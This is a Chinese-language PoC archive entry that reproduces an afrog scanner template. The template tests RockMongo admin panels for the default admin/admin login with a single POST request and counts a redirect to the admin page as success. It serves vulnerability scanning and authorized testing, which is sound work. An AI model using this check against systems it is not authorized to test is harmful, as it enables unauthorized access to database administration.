---
title: 'rockmongo-default-password: Rockmongo Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: RockMongo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/rockmongo-default-password.yaml
biupoc_url: https://poc.biu.life/ti/IbnjHaO9wWSHkKTzhfXx4N75feuQuhglYwT7hj-oDBagFVbek8mPMgPtfRjFafPunx13ebTEFsyutXr9GzA
references:
- https://stackoverflow.com/questions/9502995/changing-default-username-password-in-rockmongo
- https://serverfault.com/questions/331315/how-to-change-the-default-admin-username-and-admin-password-in-rockmongo
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rockmongo/rockmongo-default-login.yaml
- https://github.com/iwind/rockmongo/blob/master/config.php
- https://www.sitepoint.com/rockmongo-for-php-powered-mongodb-administration/
- https://www.tutorialspoint.com/mongodb/working_with_rockmongo.htm
- https://www.benmccann.com/installing-rockmongo-gui-ubuntu/
- https://ostechnix.com/rockmongo-graphical-mongodb-administration-tool/
- https://hub.docker.com/r/javierjeronimo/rockmongo
- https://www.exploit-db.com/exploits/39682
---

# rockmongo-default-password: Rockmongo Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IbnjHaO9wWSHkKTzhfXx4N75feuQuhglYwT7hj-oDBagFVbek8mPMgPtfRjFafPunx13ebTEFsyutXr9GzA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：RockMongo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="RockMongo"

## PoC

```yaml
id: rockmongo-default-password

info:
  name: Rockmongo Default Password
  author: B1anda0
  severity: high
  verified: true
  description: |-
    app="RockMongo"
  tags: rockmongo,default-password
  created: 2023/10/30

rules:
  r0:
    request:
      method: POST
      path: /index.php?action=login.index&host=0
      body: more=0&host=0&username=admin&password=admin&db=&lang=zh_cn&expire=3
    expression: response.status == 302 && response.headers["location"] == "/index.php?action=admin.index&host=0"
expression: r0()
```

独立文件：[`pocs/2025/2025_rockmongo-default-password-rockmongo-default-password.yaml`](../../pocs/2025/2025_rockmongo-default-password-rockmongo-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/rockmongo-default-password.yaml
- https://stackoverflow.com/questions/9502995/changing-default-username-password-in-rockmongo
- https://serverfault.com/questions/331315/how-to-change-the-default-admin-username-and-admin-password-in-rockmongo
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rockmongo/rockmongo-default-login.yaml
- https://github.com/iwind/rockmongo/blob/master/config.php
- https://www.sitepoint.com/rockmongo-for-php-powered-mongodb-administration/
- https://www.tutorialspoint.com/mongodb/working_with_rockmongo.htm
- https://www.benmccann.com/installing-rockmongo-gui-ubuntu/
- https://ostechnix.com/rockmongo-graphical-mongodb-administration-tool/
- https://hub.docker.com/r/javierjeronimo/rockmongo
- https://www.exploit-db.com/exploits/39682
